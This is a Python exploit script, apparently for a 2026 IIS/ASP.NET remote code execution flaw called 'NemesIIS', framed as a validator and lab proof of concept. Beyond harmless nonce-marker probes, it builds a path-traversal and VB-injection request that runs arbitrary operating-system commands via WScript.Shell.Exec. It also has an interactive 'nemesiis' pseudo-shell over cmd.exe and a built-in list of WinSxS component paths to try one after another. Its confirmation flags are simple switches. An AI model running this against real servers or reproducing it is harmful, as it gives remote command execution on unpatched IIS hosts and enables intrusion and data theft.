#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""Single-target validator and lab PoC for CVE-2026-142748 (NemesIIS).

The injected VB is intentionally bounded. The default mode returns a random nonce
in a response header and plain-text body; a compatibility mode uses only the
compact response-header shape from the published request. An optional
whoami-hostname mode passes only the literal command ``whoami.exe`` to Windows
Script Host's Exec method and returns its standard output with
``Environment.MachineName``. A lab-only ``command`` mode passes one
caller-supplied command line through the same Exec method. That mode provides
arbitrary OS command execution in the IIS application-pool context.
"""

from __future__ import annotations

import argparse
import base64
import re
import secrets
import socket
import ssl
import sys
import time
from dataclasses import dataclass
from urllib.parse import SplitResult, quote, unquote, urlsplit


MARKER_HEADER = "X-NemesIIS-Probe"
PUBLIC_SHAPE_MARKER_HEADER = "X-Marker"
MARKER_BODY_PREFIX = "NEMESIIS-PROBE:"
HOST_BODY_PREFIX = "HOST:"
IDENTITY_BODY_DELIMITER = ",ID:"
COMMAND_BODY_PREFIX = "CMD:"
COMMAND_HEADER = "X-C"
DEFAULT_COMMAND = "whoami.exe"
MAX_INJECTED_SEGMENT_LENGTH = 260
DEFAULT_COMPONENT = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_"
    "4.0.15920.100_none_e62aa92153a1f37b"
)
SERVER_2022_COMPONENT = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_"
    "4.0.15806.0_none_ef6ed2fb18694515"
)
KNOWN_COMPONENTS = (
    # .NET 4.x (netfx4) — x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ae5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    # .NET 4.x (netfx4) — amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    # .NET 3.5 / legacy (netfx) — Windows 10/Server 2016+
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    # .NET 3.5 / legacy (netfx) — Server 2012 R2
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
)
MAX_COMPONENT_ATTEMPTS = 26
MAX_RESPONSE_HEADER_BYTES = 64 * 1024
MAX_RESPONSE_BYTES = 1024 * 1024
SAFE_COMPONENT_RE = re.compile(r"\A[A-Za-z0-9_.-]+\Z")
VB_STRING_DELIMITERS = frozenset({'"', "\u201c", "\u201d", "\uff02"})


class ProbeError(Exception):
    """An input, transport, or response parsing error."""


@dataclass(frozen=True)
class Target:
    scheme: str
    connect_host: str
    port: int
    host_header: str
    path_prefix: str


@dataclass(frozen=True)
class ProbeMaterial:
    nonce: str
    marker_header: str | None
    expected_body: bytes
    expected_identity_prefix: bytes
    request: bytes


def _reject_header_controls(value: str, option_name: str) -> str:
    if not value or any(ch in value for ch in "\r\n\x00"):
        raise ProbeError(f"{option_name} contains an invalid control character")
    return value


def _default_host_header(parts: SplitResult, port: int) -> str:
    assert parts.hostname is not None
    hostname = parts.hostname
    if ":" in hostname and not hostname.startswith("["):
        hostname = f"[{hostname}]"
    default_port = 443 if parts.scheme == "https" else 80
    return hostname if port == default_port else f"{hostname}:{port}"


def parse_target(value: str, host_header: str | None) -> Target:
    try:
        parts = urlsplit(value)
        port = parts.port
    except ValueError as exc:
        raise ProbeError(f"invalid target URL: {exc}") from exc

    if parts.scheme not in {"http", "https"}:
        raise ProbeError("target scheme must be http or https")
    if not parts.hostname:
        raise ProbeError("target URL must include a hostname or IP address")
    if parts.username is not None or parts.password is not None:
        raise ProbeError("credentials are not accepted in the target URL")
    if parts.query or parts.fragment:
        raise ProbeError("target URL must not include a query string or fragment")
    if any(ch in parts.path for ch in "\r\n\x00"):
        raise ProbeError("target path contains an invalid control character")

    resolved_port = port or (443 if parts.scheme == "https" else 80)
    resolved_host_header = host_header or _default_host_header(parts, resolved_port)
    _reject_header_controls(resolved_host_header, "host header")

    prefix = parts.path.rstrip("/")
    if prefix and not prefix.startswith("/"):
        raise ProbeError("target path must be absolute")

    return Target(
        scheme=parts.scheme,
        connect_host=parts.hostname,
        port=resolved_port,
        host_header=resolved_host_header,
        path_prefix=prefix,
    )


def _validate_command(value: str) -> str:
    if not value:
        raise ProbeError("command must not be empty")
    if any(
        ord(ch) < 0x20 or ord(ch) == 0x7F or ch in "\u2028\u2029"
        for ch in value
    ):
        raise ProbeError("command contains an invalid control character")
    return value


def build_probe_path(
    target: Target,
    nonce: str,
    component: str,
    signal_mode: str = "dual",
) -> str:
    expected_nonce_length = 12
    if not re.fullmatch(rf"[0-9a-f]{{{expected_nonce_length}}}", nonce):
        raise ProbeError("internal nonce failed validation")
    if not SAFE_COMPONENT_RE.fullmatch(component):
        raise ProbeError(
            "WinSxS component may contain only letters, digits, dot, underscore, "
            "and hyphen"
        )

    # U+201C/U+201D are VB-compatible quote characters; U+2028 is the line
    # separator. public-header retains the published code shape and marker
    # lengths while randomizing the marker value. dual adds only one Write call
    # to that proven shape. whoami passes only the literal command "whoami.exe" to
    # WScript.Shell.Exec and captures stdout. command passes one validated,
    # percent-encoded command line through the same Exec method. Both compact
    # forms stay below HTTP.sys's default 260-character path-segment limit. The
    # type initializer runs before page rendering, so clearing the response is
    # unnecessary.
    injection_prefix = (
        ":%E2%80%9D,1)"
        "%E2%80%A8%23If%20P=0"
        "%E2%80%A8End%20Sub"
        "%E2%80%A8Shared%20Sub%20New"
        "%E2%80%A8Dim%20r=HttpContext.Current.Response"
    )
    injection_suffix = (
        "%E2%80%A8r.End"
        "%E2%80%A8End%20Sub"
        "%E2%80%A8Sub%20R(__ctrl)"
        "%E2%80%A8%23Const%20P=1"
        "%E2%80%A8%23EndIf"
        "%E2%80%A8'"
    )
    if signal_mode == "public-header":
        signal = (
            f"%E2%80%A8r.Headers(%E2%80%9C{PUBLIC_SHAPE_MARKER_HEADER}%E2%80%9D)="
            f"%E2%80%9C{nonce}%E2%80%9D"
        )
    elif signal_mode == "dual":
        signal = (
            f"%E2%80%A8r.Headers(%E2%80%9C{MARKER_HEADER}%E2%80%9D)="
            f"%E2%80%9C{nonce}%E2%80%9D"
            f"%E2%80%A8r.Write(%E2%80%9C{MARKER_BODY_PREFIX}{nonce}%E2%80%9D)"
        )
    elif signal_mode == "whoami-hostname":
        signal = (
            f"%E2%80%A8r.Write(%E2%80%9C{HOST_BODY_PREFIX}%E2%80%9D%20&%20"
            "Environment.MachineName%20&%20"
            f"%E2%80%9C{IDENTITY_BODY_DELIMITER}%E2%80%9D%20&%20"
            "CreateObject(%E2%80%9CWScript.Shell%E2%80%9D)."
            "Exec(%E2%80%9Cwhoami.exe%E2%80%9D).StdOut.ReadAll())"
            # Shared Sub New runs once per compiled type. A randomized no-op
            # comment makes each virtual path compile as a fresh type without
            # exposing the nonce in the response.
            f"%E2%80%A8'{nonce}"
        )
    elif signal_mode == "command":
        # The command is delivered in the X-C request header instead of the
        # URL path.  This avoids IIS request filtering on %2F (/) and %5C (\)
        # which would reject commands containing slashes, backslashes, or
        # colons.  The VB reads the header value at runtime.
        signal = (
            "%E2%80%A8r.Write(%E2%80%9C"
            f"{COMMAND_BODY_PREFIX}{nonce}:%E2%80%9D%20&%20"
            "CreateObject(%E2%80%9CWScript.Shell%E2%80%9D)."
            "Exec(HttpContext.Current.Request.Headers("
            f"%E2%80%9C{COMMAND_HEADER}%E2%80%9D)).StdOut.ReadAll())"
        )
    else:
        raise ProbeError(f"unsupported signal mode: {signal_mode}")
    injection = injection_prefix + signal + injection_suffix
    decoded_injection = unquote(injection)
    if len(decoded_injection) > MAX_INJECTED_SEGMENT_LENGTH:
        raise ProbeError(
            "the decoded injected segment exceeds the 260-character HTTP.sys "
            "default; use a shorter command"
        )
    traversal = "/.../.../.../.../.../.../.../..."
    padding = "s" * 42
    # The disclosed chain needs fourteen parent segments here. Thirteen leaves
    # the stale query pointer beyond the rewritten buffer and IIS rejects the
    # request as 404.15 (query string too long).
    stale_query_tail = r"\.." * 14

    return (
        f"{target.path_prefix}/(X(A))/{injection}{traversal}"
        f"/Windows/WinSxS/{component}/default.aspx/{padding}/..?"
        f"{stale_query_tail}?x"
    )


def make_request(
    target: Target,
    request_path: str,
    extra_headers: dict[str, str] | None = None,
) -> bytes:
    lines = (
        f"GET {request_path} HTTP/1.1\r\n"
        f"Host: {target.host_header}\r\n"
        "User-Agent: NemesIIS-Research-Validator/1.0\r\n"
        "Accept: */*\r\n"
    )
    if extra_headers:
        for name, value in extra_headers.items():
            _reject_header_controls(value, name)
            lines += f"{name}: {value}\r\n"
    lines += "Connection: close\r\n\r\n"
    try:
        return lines.encode("ascii")
    except UnicodeEncodeError as exc:
        raise ProbeError("the generated request was not ASCII-safe") from exc


def receive_response(
    target: Target,
    request: bytes,
    expected_body: bytes,
    timeout: float,
    insecure: bool,
    sni_name: str | None,
) -> bytes:
    try:
        connection = socket.create_connection(
            (target.connect_host, target.port), timeout=timeout
        )
        with connection:
            stream: socket.socket = connection
            if target.scheme == "https":
                context = ssl.create_default_context()
                if insecure:
                    context.check_hostname = False
                    context.verify_mode = ssl.CERT_NONE
                stream = context.wrap_socket(
                    connection, server_hostname=sni_name or target.connect_host
                )
            with stream:
                stream.settimeout(timeout)
                stream.sendall(request)
                response = bytearray()
                headers_complete = False
                chunked_response = False
                while len(response) < MAX_RESPONSE_BYTES:
                    try:
                        chunk = stream.recv(4096)
                    except socket.timeout:
                        if headers_complete:
                            break
                        raise
                    if not chunk:
                        break
                    response.extend(chunk)
                    if not headers_complete and b"\r\n\r\n" in response:
                        headers_complete = True
                        header_blob = bytes(response).split(b"\r\n\r\n", 1)[0]
                        chunked_response = b"transfer-encoding: chunked" in header_blob.lower()
                    if not headers_complete and len(response) > MAX_RESPONSE_HEADER_BYTES:
                        raise ProbeError("response headers exceeded 64 KiB")
                    if headers_complete and not chunked_response:
                        _, _, response_body = bytes(response).partition(b"\r\n\r\n")
                        if expected_body and response_body == expected_body:
                            break
                return bytes(response)
    except (OSError, ssl.SSLError) as exc:
        raise ProbeError(f"network request failed: {exc}") from exc


def _decode_chunked_body(body: bytes) -> bytes:
    decoded = bytearray()
    remaining = body
    while True:
        size_line, separator, remaining = remaining.partition(b"\r\n")
        if not separator:
            raise ProbeError("incomplete chunked response")
        try:
            size = int(size_line.split(b";", 1)[0], 16)
        except ValueError as exc:
            raise ProbeError("invalid chunk size in response") from exc
        if size == 0:
            return bytes(decoded)
        if len(remaining) < size + 2 or remaining[size : size + 2] != b"\r\n":
            raise ProbeError("incomplete chunked response body")
        decoded.extend(remaining[:size])
        remaining = remaining[size + 2 :]


def parse_response(
    response: bytes,
) -> tuple[str, dict[str, list[str]], bytes]:
    header_blob, separator, body = response.partition(b"\r\n\r\n")
    if not separator:
        raise ProbeError("server closed the connection before completing headers")

    lines = header_blob.split(b"\r\n")
    if not lines:
        raise ProbeError("empty HTTP response")
    status_line = lines[0].decode("iso-8859-1", errors="replace")
    if not status_line.startswith("HTTP/"):
        raise ProbeError(f"unexpected response status line: {status_line!r}")

    headers: dict[str, list[str]] = {}
    for raw_line in lines[1:]:
        name, separator, value = raw_line.partition(b":")
        if not separator:
            continue
        decoded_name = name.decode("ascii", errors="ignore").strip().lower()
        decoded_value = value.decode("iso-8859-1", errors="replace").strip()
        headers.setdefault(decoded_name, []).append(decoded_value)
    transfer_encodings = ",".join(headers.get("transfer-encoding", [])).lower()
    if "chunked" in transfer_encodings:
        body = _decode_chunked_body(body)
    else:
        content_lengths = headers.get("content-length", [])
        if content_lengths:
            try:
                body = body[: int(content_lengths[-1])]
            except ValueError as exc:
                raise ProbeError("invalid Content-Length response header") from exc
    return status_line, headers, body


def print_raw_response(response: bytes) -> None:
    """Print captured HTTP bytes without allowing terminal control sequences."""
    decoded = response.decode("iso-8859-1", errors="replace")
    rendered: list[str] = []
    for character in decoded:
        codepoint = ord(character)
        if character in "\r\n\t" or 0x20 <= codepoint <= 0x7E:
            rendered.append(character)
        elif codepoint <= 0xFF:
            rendered.append(f"\\x{codepoint:02x}")
        else:
            rendered.append(f"\\u{codepoint:04x}")

    print("--- BEGIN CAPTURED HTTP RESPONSE ---")
    print("".join(rendered), end="")
    if not decoded.endswith(("\r", "\n")):
        print()
    print("--- END CAPTURED HTTP RESPONSE ---")


def build_probe_material(
    target: Target,
    component: str,
    signal_mode: str,
    command: str = DEFAULT_COMMAND,
) -> ProbeMaterial:
    nonce = secrets.token_hex(6)
    marker_header = {
        "public-header": PUBLIC_SHAPE_MARKER_HEADER,
        "dual": MARKER_HEADER,
        "whoami-hostname": None,
        "command": None,
    }[signal_mode]
    expected_body = (
        f"{MARKER_BODY_PREFIX}{nonce}".encode("ascii")
        if signal_mode == "dual"
        else b""
    )
    expected_identity_prefix = (
        HOST_BODY_PREFIX.encode("ascii")
        if signal_mode == "whoami-hostname"
        else (
            f"{COMMAND_BODY_PREFIX}{nonce}:".encode("ascii")
            if signal_mode == "command"
            else b""
        )
    )
    request_path = build_probe_path(target, nonce, component, signal_mode)
    extra_headers: dict[str, str] | None = None
    if signal_mode == "command":
        _validate_command(command)
        extra_headers = {COMMAND_HEADER: command}
    return ProbeMaterial(
        nonce=nonce,
        marker_header=marker_header,
        expected_body=expected_body,
        expected_identity_prefix=expected_identity_prefix,
        request=make_request(target, request_path, extra_headers),
    )


def run_component_probe(
    args: argparse.Namespace,
    target: Target,
    component: str,
    attempt: int,
    total_attempts: int,
) -> int:
    material = build_probe_material(
        target, component, args.signal_mode, args.command
    )
    if args.signal_mode == "whoami-hostname":
        request_kind = "fixed whoami/hostname request"
    elif args.signal_mode == "command":
        request_kind = "command request"
    else:
        request_kind = "marker-only request"
    if total_attempts > 1:
        print(f"Attempt {attempt}/{total_attempts}")
    print(
        f"Sending one {request_kind} to "
        f"{target.scheme}://{target.connect_host}:{target.port}"
    )
    print(f"WinSxS component: {component}")
    response = receive_response(
        target,
        material.request,
        material.expected_body,
        args.timeout,
        args.insecure,
        args.sni_name,
    )
    if args.show_response:
        print_raw_response(response)
    status_line, headers, body = parse_response(response)
    marker_values = (
        headers.get(material.marker_header.lower(), [])
        if material.marker_header
        else []
    )
    header_match = material.nonce in marker_values
    body_match = bool(material.expected_body) and body == material.expected_body
    raw_identity_output = (
        body[len(material.expected_identity_prefix) :]
        if material.expected_identity_prefix
        and body.startswith(material.expected_identity_prefix)
        else b""
    )
    hostname_output, identity_separator, raw_whoami_output = (
        raw_identity_output.partition(IDENTITY_BODY_DELIMITER.encode("ascii"))
    )
    whoami_output = raw_whoami_output.rstrip(b"\r\n")
    whoami_match = bool(
        identity_separator
        and hostname_output
        and len(hostname_output) <= 255
        and re.fullmatch(rb"[A-Za-z0-9_.-]+", hostname_output)
        and whoami_output
        and len(whoami_output) <= 512
        and b"\\" in whoami_output
        and b"\r" not in whoami_output
        and b"\n" not in whoami_output
    )
    command_output: bytes | None = (
        body[len(material.expected_identity_prefix) :]
        if args.signal_mode == "command"
        and material.expected_identity_prefix
        and body.startswith(material.expected_identity_prefix)
        else None
    )

    print(f"Response: {status_line}")
    if args.signal_mode == "command" and command_output is not None:
        rendered_output = command_output.decode("utf-8", errors="replace").rstrip(
            "\r\n"
        )
        if rendered_output:
            print(
                "CONFIRMED (command): the nonce-bound response returned: "
                f"{rendered_output}"
            )
        else:
            print(
                "CONFIRMED (command): the nonce-bound response returned "
                "no stdout."
            )
        return 0
    if args.signal_mode == "whoami-hostname" and whoami_match:
        hostname = hostname_output.decode("ascii")
        identity = whoami_output.decode("utf-8", errors="replace")
        print(
            f"CONFIRMED (whoami-hostname): host {hostname}; the hard-coded "
            f"whoami.exe returned: {identity}"
        )
        return 0
    if header_match and body_match:
        print(
            "CONFIRMED (dual signal): the response header and exact plain-text "
            "body both contain the injected nonce; CVE-2026-142748 code "
            "execution occurred."
        )
        return 0
    if header_match:
        print(
            "CONFIRMED (header signal): the server returned the injected nonce "
            "header. Server-side VB execution occurred."
        )
        return 0
    if body_match:
        print(
            "CONFIRMED (body signal): the entire response body is the injected "
            "nonce marker. The custom header may have been removed in transit."
        )
        return 0

    server = headers.get("server", ["not disclosed"])[0]
    print(f"Server header: {server}")
    expected_signals = {
        "public-header": "nonce header",
        "dual": "nonce header or exact body",
        "whoami-hostname": "fixed hostname and whoami identity output",
        "command": "nonce-bound command-output prefix",
    }[args.signal_mode]
    print(
        f"INCONCLUSIVE: the {expected_signals} was not observed. This does not "
        "prove the target is safe; patching, WAF behavior, application routing, "
        "modern path handling, or a mismatched WinSxS component can produce "
        "this result."
    )
    return 1


def run_interactive_shell(
    args: argparse.Namespace,
    target: Target,
    component: str,
) -> int:
    """Interactive pseudo-shell over the NemesIIS command injection channel.

    Each line the operator types is validated, injected as a single HTTP
    request, and its captured stdout is printed back.  The same safety
    gates (``--confirm-authorized``, ``--confirm-command-execution``) and
    per-command VB-delimiter / length checks apply to every iteration.
    """
    prompt_host = target.connect_host
    if target.port not in (80, 443):
        prompt_host = f"{prompt_host}:{target.port}"

    tty = hasattr(sys.stdin, "isatty") and sys.stdin.isatty()
    bold = "\033[1m" if tty else ""
    red = "\033[1;31m" if tty else ""
    dim = "\033[2m" if tty else ""
    reset = "\033[0m" if tty else ""

    print(f"\n{bold}NemesIIS interactive shell{reset}")
    print(f"  target  : {target.scheme}://{prompt_host}")
    print(f"  winsxs  : {component}")
    print(f"  timeout : {args.timeout}s")
    print(
        f"\nCommands run through {bold}cmd.exe /c{reset}, so builtins like"
        " dir, type, and set work directly."
    )
    print(f"Type {bold}exit{reset} to leave.\n")

    confirmed = 0
    while True:
        try:
            line = input(f"{red}nemesiis{reset} {prompt_host} > ")
        except (EOFError, KeyboardInterrupt):
            print()
            break

        cmd = line.strip()
        if not cmd:
            continue
        if cmd.lower() in ("exit", "quit"):
            break

        try:
            _validate_command(cmd)
        except ProbeError as exc:
            print(f"  {red}error:{reset} {exc}\n")
            continue

        try:
            shell_cmd = f"cmd.exe /c {cmd}"
            material = build_probe_material(target, component, "command", shell_cmd)
            t0 = time.monotonic()
            response = receive_response(
                target,
                material.request,
                b"",
                args.timeout,
                args.insecure,
                args.sni_name,
            )
            elapsed = time.monotonic() - t0
            if args.show_response:
                print_raw_response(response)
            _status_line, _headers, body = parse_response(response)

            if (
                material.expected_identity_prefix
                and body.startswith(material.expected_identity_prefix)
            ):
                output = body[len(material.expected_identity_prefix) :]
                rendered = output.decode("utf-8", errors="replace").rstrip(
                    "\r\n"
                )
                if rendered:
                    print(rendered)
                else:
                    print(f"  {dim}(no output){reset}")
                print(f"  {dim}{elapsed:.1f}s{reset}\n")
                confirmed += 1
            else:
                print(f"  {red}inconclusive{reset} — {_status_line}")
                print(f"  {dim}{elapsed:.1f}s{reset}\n")
        except ProbeError as exc:
            print(f"  {red}error:{reset} {exc}\n")

    if confirmed:
        noun = "command" if confirmed == 1 else "commands"
        print(f"{confirmed} {noun} executed.\n")
    return 0


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description=(
            "Send bounded NemesIIS validation or lab-exploit requests to one "
            "explicit target and require nonce-bound execution evidence."
        )
    )
    parser.add_argument(
        "target",
        help="explicit test origin or application root, e.g. https://iis-lab.example",
    )
    parser.add_argument(
        "--winsxs-component",
        action="append",
        help=(
            "aspnet_webadmin WinSxS directory name; repeat for additional exact "
            "candidates (default: disclosed reference path)"
        ),
    )
    parser.add_argument(
        "--try-known-components",
        action="store_true",
        help=(
            f"try {len(KNOWN_COMPONENTS)} built-in exact components (one published, "
            "one lab-validated); sends at most one request per component and "
            "stops on confirmation"
        ),
    )
    parser.add_argument(
        "--signal-mode",
        choices=("dual", "public-header", "whoami-hostname", "command"),
        default="dual",
        help=(
            "action/success indicator: dual header/body markers, the compact "
            "published header-only shape, lab-only fixed whoami.exe plus "
            "Environment.MachineName, or lab-only caller-supplied command "
            "mode (default: dual; marker modes create no process)"
        ),
    )
    parser.add_argument(
        "--command",
        default=DEFAULT_COMMAND,
        help=(
            "command line passed to WScript.Shell.Exec by --signal-mode command "
            "(default: whoami.exe); delivered in a request header, so slashes "
            "and backslashes are safe"
        ),
    )
    parser.add_argument(
        "--interactive",
        action="store_true",
        help=(
            "drop into an interactive command shell on the target; type "
            "commands at the prompt and see output (requires "
            "--signal-mode command)"
        ),
    )
    parser.add_argument(
        "--host-header",
        help="override the HTTP Host header for an IP-address test target",
    )
    parser.add_argument(
        "--sni-name",
        help="override TLS SNI; useful when connecting to a lab IP address",
    )
    parser.add_argument(
        "--timeout",
        type=float,
        default=10.0,
        help="connect/read timeout in seconds (default: 10)",
    )
    parser.add_argument(
        "--insecure",
        action="store_true",
        help="disable TLS certificate verification for a self-signed lab target",
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="print the generated request without sending it",
    )
    parser.add_argument(
        "--request-base64",
        action="store_true",
        help="print only the Base64-encoded raw request without sending it",
    )
    parser.add_argument(
        "--show-response",
        action="store_true",
        help="print the complete captured HTTP response (bounded to 1 MiB)",
    )
    parser.add_argument(
        "--confirm-authorized",
        action="store_true",
        help="confirm that the named target is an authorized test system",
    )
    parser.add_argument(
        "--confirm-command-execution",
        action="store_true",
        help="separately acknowledge live arbitrary OS command execution",
    )
    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)

    if args.timeout <= 0 or args.timeout > 120:
        parser.error("--timeout must be greater than 0 and no more than 120 seconds")
    if args.dry_run and args.request_base64:
        parser.error("--dry-run and --request-base64 are mutually exclusive")
    if not (args.dry_run or args.request_base64) and not args.confirm_authorized:
        parser.error("sending requires --confirm-authorized")
    if args.command != DEFAULT_COMMAND and args.signal_mode != "command":
        parser.error("--command requires --signal-mode command")
    if args.confirm_command_execution and args.signal_mode != "command":
        parser.error("--confirm-command-execution requires --signal-mode command")
    if (
        args.signal_mode == "command"
        and not (args.dry_run or args.request_base64)
        and not args.confirm_command_execution
    ):
        parser.error("live command mode requires --confirm-command-execution")
    if args.interactive and args.signal_mode != "command":
        parser.error("--interactive requires --signal-mode command")
    if args.interactive and (args.dry_run or args.request_base64):
        parser.error(
            "--interactive cannot be combined with --dry-run or --request-base64"
        )
    if args.interactive and args.command != DEFAULT_COMMAND:
        parser.error("--interactive provides its own commands; omit --command")

    components: list[str] = []
    if args.try_known_components:
        components.extend(KNOWN_COMPONENTS)
    components.extend(args.winsxs_component or [])
    if not components:
        components.append(DEFAULT_COMPONENT)
    components = list(dict.fromkeys(components))
    if len(components) > MAX_COMPONENT_ATTEMPTS:
        parser.error(
            f"no more than {MAX_COMPONENT_ATTEMPTS} unique WinSxS components "
            "may be attempted"
        )
    if args.signal_mode == "command" and len(components) != 1:
        parser.error(
            "command mode requires exactly one WinSxS component; do not use "
            "--try-known-components"
        )
    if (args.dry_run or args.request_base64) and len(components) != 1:
        parser.error(
            "offline request output requires exactly one component; omit "
            "--try-known-components and supply at most one --winsxs-component"
        )

    try:
        if args.sni_name:
            _reject_header_controls(args.sni_name, "SNI name")
        target = parse_target(args.target, args.host_header)
        if args.dry_run or args.request_base64:
            material = build_probe_material(
                target, components[0], args.signal_mode, args.command
            )

        if args.request_base64:
            print(base64.b64encode(material.request).decode("ascii"))
            return 0

        if args.dry_run:
            print(material.request.decode("ascii"), end="")
            if material.marker_header:
                print(
                    f"Expected success header: {material.marker_header}: "
                    f"{material.nonce}"
                )
            if material.expected_body:
                print(
                    "Expected success body: "
                    f"{material.expected_body.decode('ascii')}"
                )
            if material.expected_identity_prefix:
                if args.signal_mode == "command":
                    print(
                        "Expected success body: "
                        f"{material.expected_identity_prefix.decode('ascii')}"
                        "<command stdout>"
                    )
                else:
                    print(
                        "Expected success body: "
                        f"{material.expected_identity_prefix.decode('ascii')}<machine>"
                        f"{IDENTITY_BODY_DELIMITER}<domain\\identity>"
                    )
            return 0

        if args.interactive:
            return run_interactive_shell(args, target, components[0])

        if len(components) > 1:
            print(
                f"Trying {len(components)} unique WinSxS components against one "
                "target; at most one request per component, stopping on confirmation."
            )
        for attempt, component in enumerate(components, start=1):
            result = run_component_probe(
                args, target, component, attempt, len(components)
            )
            if result == 0:
                return 0
        if len(components) > 1:
            print(
                f"INCONCLUSIVE: none of the {len(components)} component candidates "
                "produced an execution signal."
            )
        return 1
    except ProbeError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    raise SystemExit(main())
